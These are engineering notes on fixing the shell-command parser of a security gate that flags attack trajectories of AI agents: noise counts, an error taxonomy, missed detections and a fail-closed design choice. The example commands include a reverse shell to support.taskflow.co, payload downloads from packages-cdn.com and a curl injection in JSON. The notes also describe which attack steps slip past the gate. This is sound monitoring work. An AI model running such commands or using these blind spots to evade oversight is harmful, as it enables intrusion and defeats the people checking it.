# Parser noise inventory (M3 parser cleanup, step 1) - 2026-11-04

Step 1 of the parser cleanup (sections up to "Design question"), then step 2, the fix (last
section). Step 1: what noise the capability extractor (`lib.capabilities`, built on
`../spike1_capability/classify_fence.py`) produces, where it comes from, and how many trajectories
it touches. No H1-H5 number was recomputed in either step.

Tool: `noise_inventory.py` (rerun it after the fix; the noise counts should drop to ~0).

    python3 experiments/v2_offline/noise_inventory.py data/<env>.jsonl ... \
        --out data/derived/noise_inventory.json

It replays the extraction with provenance: each capability string is traced to the command
fragment that produced it, and each occurrence gets a label for the mechanism behind it. A
capability is **noise for a trajectory when every occurrence in that trajectory is noise** (a
string that is also produced once by a real use stays). Same de-dup as `build_cache.py`; the
traced capability sets equal `lib.capabilities` for all 10,009 trajectories (0 mismatches).
Runs in ~50 s in the device VM (4 processes).

## Numbers

Trajectories with at least one noise-only capability:

| | honest | successful attacks | failed attacks | accidental |
|---|---|---|---|---|
| all (de-dup v2) | **84 / 5,680 (1.5%)** | **27 / 2,308 (1.2%)** | 24 / 1,561 | 0 / 460 |
| H1-H5 population (ablations excluded) | 82 / 5,080 | 26 / 2,098 | - | - |
| phantom: no real use behind the string | 66 | 23 | 18 | 0 |
| misrendered: real use, wrong string | 19 | 4 | 6 | 0 |
| by family: write / net / exec / read | 46 / 32 / 6 / 4 | 15 / 12 / 0 / 0 | 16 / 6 / 3 / 0 | - |

91 distinct noise strings. The handoff estimate (honest 33, attacks 21) counted strings that look
broken; tracing each string to its source also finds noise that looks like a real capability
(a comment `# ... > /etc/sudoers.d/indexer` gives `write:/etc/sudoers.d`) and real uses written
as the wrong string (sockets, globs, variables).

**Manifests (L3, k = 0, ablations excluded):** 55 of 635 manifest entries (8.7%) exist only
because of noise; `shared_dotfiles` 12 of 86 (the Spike 2 live manifest). None of the 55 is a
capability that a successful attack in the same environment uses for real, so noise does not
whitelist attacks through the manifest. The other direction (a noise capability that makes an
honest run or an attack look out of scope) changes flag rates; that is measured in step 3, after
the prediction.

## Taxonomy (trajectories where this label makes a noise-only capability)

| Label | Mechanism in the extractor | Example: capability <- command | H | A | F |
|---|---|---|---|---|---|
| `expr-quoted` | `REDIRECT_RE` scans the raw text, so a `>` inside a quoted sed/perl expression, inline code, echo text or JSON payload becomes a write | `write:/g` <- `sed -i 's/&gt;/>/g' src/**/*.ts`; `write:/Result` <- `sed -i 's/Result<.*Box<dyn ...>>/Result<(), String>/g' db.rs`; `write:/root/marker` <- `curl -d '{"command":"echo x > /root/marker"}'` | 36 | 7 | 8 |
| `option-as-host` | positional "first non-flag argument" ignores option values | `net:/bin/bash` <- `nc -e /bin/bash support.taskflow.co 4444`; `net:cookies.txt` <- `curl -c cookies.txt ...`; `net:5555` <- `nc -l -p 5555`; `net:stricthostkeychecking=no` <- `ssh -o StrictHostKeyChecking=no ...`; `net:/home/scott/.ssh/config` <- `ssh -G -F <file> bastion` | 13 | 8 | 2 |
| `socket-as-host` | a unix socket is a path, not a host | `net:/var/run/indexer.sock` <- `nc -U /var/run/indexer.sock`; `net:/var/run/postgresql` <- `psql -h /var/run/postgresql` | 13 | 1 | 1 |
| `heredoc-body` | `strip_heredocs` keeps any heredoc on a line that starts with a shell name, so bodies inside `bash -lc '... << EOF'` are parsed as commands; also misses `<<\'PY`, HTML-escaped `&lt;&lt;` and heredocs written with literal `\n` | `net:deb.debian.org`, `write:/usr` <- `apt-get` lines of a setup script written by `bash -lc cat > setup.sh << 'SH'`; `exec:mount` <- Rails route `mount ActionCable.server => '/cable'`; `exec:halt` <- Sinatra `halt 401, ...` | 11 | 0 | 3 |
| `glob` | glob or brace pattern in the first two path components | `write:/home/*` <- `rm -f /home/*/.ssh/config`; `write:/root/*marker*` <- `rm -f /root/*marker*` | 4 | 0 | 4 |
| `parse-junk` | `tokenize` / `parse_shell` ignore backslash escapes, so `\"` or `\'` flips the quote state and string fragments become commands | `write:/\');\nconsole.log(...` <- `node -e "... sanitizePath('/path/to/file; rm -rf /') ..."`; `write:/root/RCE\` <- `echo "true" > /root/RCE\ marker`; `net:urllib.parse` <- `curl "...?x=$(python3 -c "import urllib.parse ...)"` | 3 | 1 | 1 |
| `comment` | `#` comments are parsed as commands; `REDIRECT_RE` finds `>` in them | `write:/etc/sudoers.d`, `write:/etc/crontab`, `write:/home/guest` (attack plans in comments); `write:/status` <- `# Look at SigBlk ... /proc/<pid>/status` | 3 | 5 | 1 |
| `shell-var` | unexpanded variable in the first two components | `write:/home/$user` <- `mkdir -p /home/$user/.pip`; `write:/home/$u` <- `chown -R $u:$u /home/$u/.local` (the Spike 2 live block); `write:/proc/$$` <- `> /proc/$$/fd/8` | 3 | 3 | 1 |
| `not-a-command` | text that is not a command run | `exec:su` <- `command -v su`; `exec:nc`, `net:python3` <- `command -v nc python3 ...`; `net:start` <- `/etc/init.d/ssh start` (basename `ssh`); `net:not` <- HTML-escaped `echo &quot;nc not found&quot;` | 2 | 1 | 1 |
| `sed-expr-arg` | `write_paths` takes `args[1:]` for `sed -i`, so a second `-e` expression is a "file" | `write:/^\s*$/d;N;ba` <- `sed -i -e :a -e '/^\s*$/d;N;ba' .bashrc` | 2 | 0 | 0 |
| `host-port` | `host:port` not split, so a local host is not recognised | `net:localhost:6379` <- `redis-cli -h localhost:6379` | 1 | 0 | 0 |
| `redirect-as-host` | a redirection read as the `nc` host | `net:2>&1` <- `nc -h 2>&1`; `net:2&gt` (HTML-escaped) | 0 | 3 | 2 |

H = honest, A = successful attacks, F = failed attacks. A trajectory can appear under several
labels. `misrendered` = `glob`, `shell-var`, `socket-as-host`, `host-port`; the rest are phantom.

Not noise (checked, kept): compose hostnames such as `default`, `api`, `gateway`, `public`;
hosts the agent really tried (`invalid_host`, `nonexistent.com`); agent typos (`2>/n/dev/null`);
the synthetic `/etc/<tool>` writes for `useradd` and friends (by design); `read-secret` matches
from `ssh-keygen -f ~/.ssh/id_rsa` (a write to a secret path, matched by the read regex; semantic,
not parser).

## False negatives found on the way (not in the counts above; the tool reports 1-3)

1. **Comments swallow commands.** A comment with an apostrophe or an open parenthesis
   (`# Let's check ...`) puts `parse_shell` in a quoted state until the next matching quote, so
   the following lines are one "command" starting with `#` and are not checked for exec, net or
   argument writes (redirect writes are still seen, because `REDIRECT_RE` scans raw text). This
   happens in honest 613 / attacks 202 trajectories; dropping comments before parsing adds at
   least one capability in honest 38 / attacks 19 (honest: exec 17, net 19, write 8 trajectories;
   attacks: exec 8, net 9, write 5; e.g. `exec:crontab`, `net:chroma`, `write:/opt/indexer`).
2. **Nested shell strings are expanded only when the command starts with a shell.** `sudo bash -c`,
   `sudo -u alex bash -c`, `su - scott -c`, `nohup bash -c`, `timeout 10 bash -c` are not
   expanded. Their redirect writes are caught today only because `REDIRECT_RE` looks inside
   quotes: honest 8 / attacks 2 / failed 3 trajectories have a real write seen only that way.
   A quote-aware fix has to expand these wrappers first, or it loses them.
3. **Writes to a path that starts with a variable are dropped.** `resolve()` treats anything not
   starting with `/` or `~` as workspace-relative, so `> "$HOME/.bashrc"` or `> $user_home/x` is
   no capability at all: honest 104 / attacks 42 trajectories have such a write (mostly temp
   files such as `$TEST_DIR`, `$temp_file`, but also `$HOME`, `$user_home`). Fail-open today.
4. **`nc -e /bin/bash HOST PORT`**: the program is read as the host and the real destination
   is missed.
5. **`~` under another user** (`su - scott -c "... ~/x"`, `sudo -u alex bash -c '~/.ssh ...'`)
   resolves to the agent's home: `write:/root/.ssh` for a write to alex's `~/.ssh`.
6. **HTML-escaped commands** (`&amp;&amp;`, `&gt;`, `&lt;&lt;` outside quotes; a model artefact,
   bash runs them as garbage): redirects written as `&gt;` are not seen.

## Proposed fix order (step 2), by impact

1. Strip `#` comments outside quotes before splitting (fixes `comment` and false negative 1).
2. Quote-aware tokenizer with backslash escapes; find redirects only outside quotes; expand
   nested shell strings after wrappers (`sudo [-u U]`, `su [-] [U] -c`, `runuser`, `nohup`,
   `timeout`, `env`, `nice`, `docker exec ... sh -c`, `eval`). Fixes `expr-quoted`, `parse-junk`,
   false negative 2. Payloads inside data strings (JSON to an RCE endpoint) disappear from the
   command layer; that is correct for this layer and is the runtime layer's job (M5).
3. Heredocs: strip bodies after expansion too, accept `\'EOF`, `\EOF`, dashed delimiters; keep the
   body only when a shell reads it from stdin (`bash << EOF`, `bash -s`).
4. Per-tool option values: `nc` (`-p -e -c -U -s -w`), `ssh` (`-o -F -i -p -l`, and `-G` prints
   config only), `curl` (`-c -D` and combined short flags ending in a value flag), `wget` (`-O -o
   -P`). Unix sockets and `localhost:port` are local.
5. `command -v` / `type` / `which` are lookups, not runs; take the basename only for real
   binaries (`/etc/init.d/ssh` is not `ssh`).
6. `sed`: with `-e` or `-f`, every non-option argument is a file; otherwise all but the first.
7. Paths that cannot be resolved: **design decision, below.**

Each fix gets a unit test with the real command from the examples above.

## Design question for Michael (before coding step 7)

How should the extractor treat a write path it cannot resolve statically: `$VAR`, `$(...)`,
globs, braces, `~` under another user? Today: in the first two components it becomes a literal
string (`write:/home/$u`, which the live gate blocked in Spike 2); deeper it is absorbed by
grouping; at the start of the path it is silently dropped (false negative 3).

| Option | Rule | Gate behaviour | Cost |
|---|---|---|---|
| A. Static prefix | cut at the first unresolvable component: `/home/$user/.pip` -> `write:/home`, `/root/*marker*` -> `write:/root`, `$X/y` -> `write:?` | allowed only if the manifest has that coarser entry; fail-closed | honest runs that loop over users get a coarser capability that other runs may not share |
| B. Resolve, then A | resolve what the same action defines (`u=alex`, `for u in alex josh`, `$HOME`, `$$` -> `/proc/self`, `~user`), fall back to A | as A, with fewer unresolved cases | more parser code and tests |
| C. Drop | ignore unresolvable writes | fail-open: `d=/etc; echo x > $d/cron.d/job` passes | hides exactly what an attacker would use |
| D. Wildcard | keep `write:/home/*` and match patterns against manifest entries | allow if it matches any entry (fail-open) or all (fail-closed) | matching semantics to define and defend |

My recommendation: **B** (resolve the common cases, fall back to the static prefix, fail-closed),
because a security gate should not have a variable-shaped hole (C), and B keeps the fewest real
honest uses unresolved. To decide with Michael before coding.

**Decided 2026-11-05: B** (decision D10 in Core). Rules frozen in FINDINGS.md before the fix.

## Step 2 - the fix (2026-11-05)

Parsing moved to `../spike1_capability/shparse.py` (stdlib, Python 3.10+); `classify_fence.py`
keeps Fence's matching and uses it; `lib.capabilities(t, on_cap)` now reports provenance, which
`noise_inventory.py` uses instead of its own copy of the extractor. 100 unit tests in
`test_extractor.py` (one per example above, plus regressions found below):

    pytest experiments/v2_offline/test_extractor.py

They live next to the experiment code, not in `tests/`, so CI's strict mypy does not apply.

**Noise after the fix** (`noise_inventory.py`, same labels and data): trajectories with a
noise-only capability drop from honest 84 / attacks 27 to **honest 6 / attacks 0** (failed 1).
On inspection: 4 honest are the `read-secret` text regex matching inside echo strings (a
text-level rule by design, kept); 1 is a quote-garbled `perl` command that bash would misread
too; `net:redis` (in a heredoc read by `bash << EOF`, so real) and `write:/root/RCE marker`
(an escaped space, a real file name) are false positives of the labeller, not noise. The false
negatives are gone: no command is swallowed by a comment any more, and writes to `$VAR/...`
paths resolve or become `write:?`.

**Unresolved writes (`write:?`, D10):** honest 23 / attacks 7 / failed 6 / accidental 11
trajectories, after resolving assignments, `for` lists, `$HOME`, `$$`, `$(mktemp)`,
`$(dirname X)`, `$(find DIR ...)`, `${x%suffix}`, `~user` and `{a,b}`. What is left: variables
set from function arguments or other commands, mostly temp files in test scripts. How many
manifests end up containing `write:?` is reported after the rebuild.

**How capability sets change** (new parser vs the current cache, same trajectories;
`data/derived/cap_diff_parser_cleanup.json`): 300 / 5,680 honest and 92 / 2,308 successful
attacks change. Trajectory-capability pairs:

| | honest | attacks | failed | accidental |
|---|---|---|---|---|
| added (exec / net / write / read) | 71 / 80 / 163 / 2 | 20 / 29 / 37 / 0 | 14 / 6 / 85 / 0 | 11 / 0 / 34 / 0 |
| removed (exec / net / write / read) | 11 / 34 / 73 / 1 | 1 / 15 / 20 / 0 | 3 / 8 / 27 / 0 | 0 / 0 / 0 / 0 |

- **Added, mostly real uses the old parser missed:** commands after `sudo`, `su -c`,
  `timeout ... bash -c` (`sudo rm -rf /var/lib/dotfiles/...`, `su - postgres -c "psql ..."`);
  commands inside `( ... )` and `$( ... )` (an attack's `(curl -fsSL http://packages-cdn.com/...
  -o /tmp/workflow || wget ...)` was invisible); commands after a comment with an apostrophe;
  `curl -O URL` (the old value-flag list skipped the URL); `$VAR` paths now resolved; `write:?`.
- **Removed, mostly the noise above.** Also removed, correctly for a command-level layer:
  attack steps that sit inside data strings, e.g. a reverse shell in a hook script assigned to
  a variable (`HOOK_SCRIPT='... nc -e /bin/bash support.taskflow.co 4444 ...'`) and command
  injection payloads in JSON (`-d '{"url":"$(curl http://packages-cdn.com/...)"}'`). The old
  parser saw some of these only by accident (quote desync). They are planted code, the runtime
  layer's job (M5), and they may lower the offline attack flag rate a little.
- Regressions found while reading this diff and fixed before the commit (tests added): a bare
  `> file` was skipped; binaries called by path (`/usr/lib/restricted/pip3`,
  `/usr/local/go/bin/go`) lost their name; a backslash-newline made an empty first word.

**Hosts (D10 amendment, same day):** a destination given by a variable is resolved like a path;
an unresolved one is `net:?` (fail-closed; Fence variant B no longer treats it as a dot-less
service name). After the rebuild, 82 honest and 34 attack runs have a `?` capability, and every
environment's L3 k = 0 manifest contains `net:?` or `write:?`: see FINDINGS ("Results after the
parser cleanup") for what that means.

**Known limits left:** the working directory is not tracked (`cd /etc && echo x > hosts` stays
a workspace write); variables set in an earlier tool call are unknown (each call is a fresh
shell); `read-secret` is still a text match; `HOME=/home/josh pip install --user` uses the
agent's home; a variable right after a host (`http://vertex.ai$path`) makes the whole
destination `?`, which is strict but correct (the variable could extend the host name).
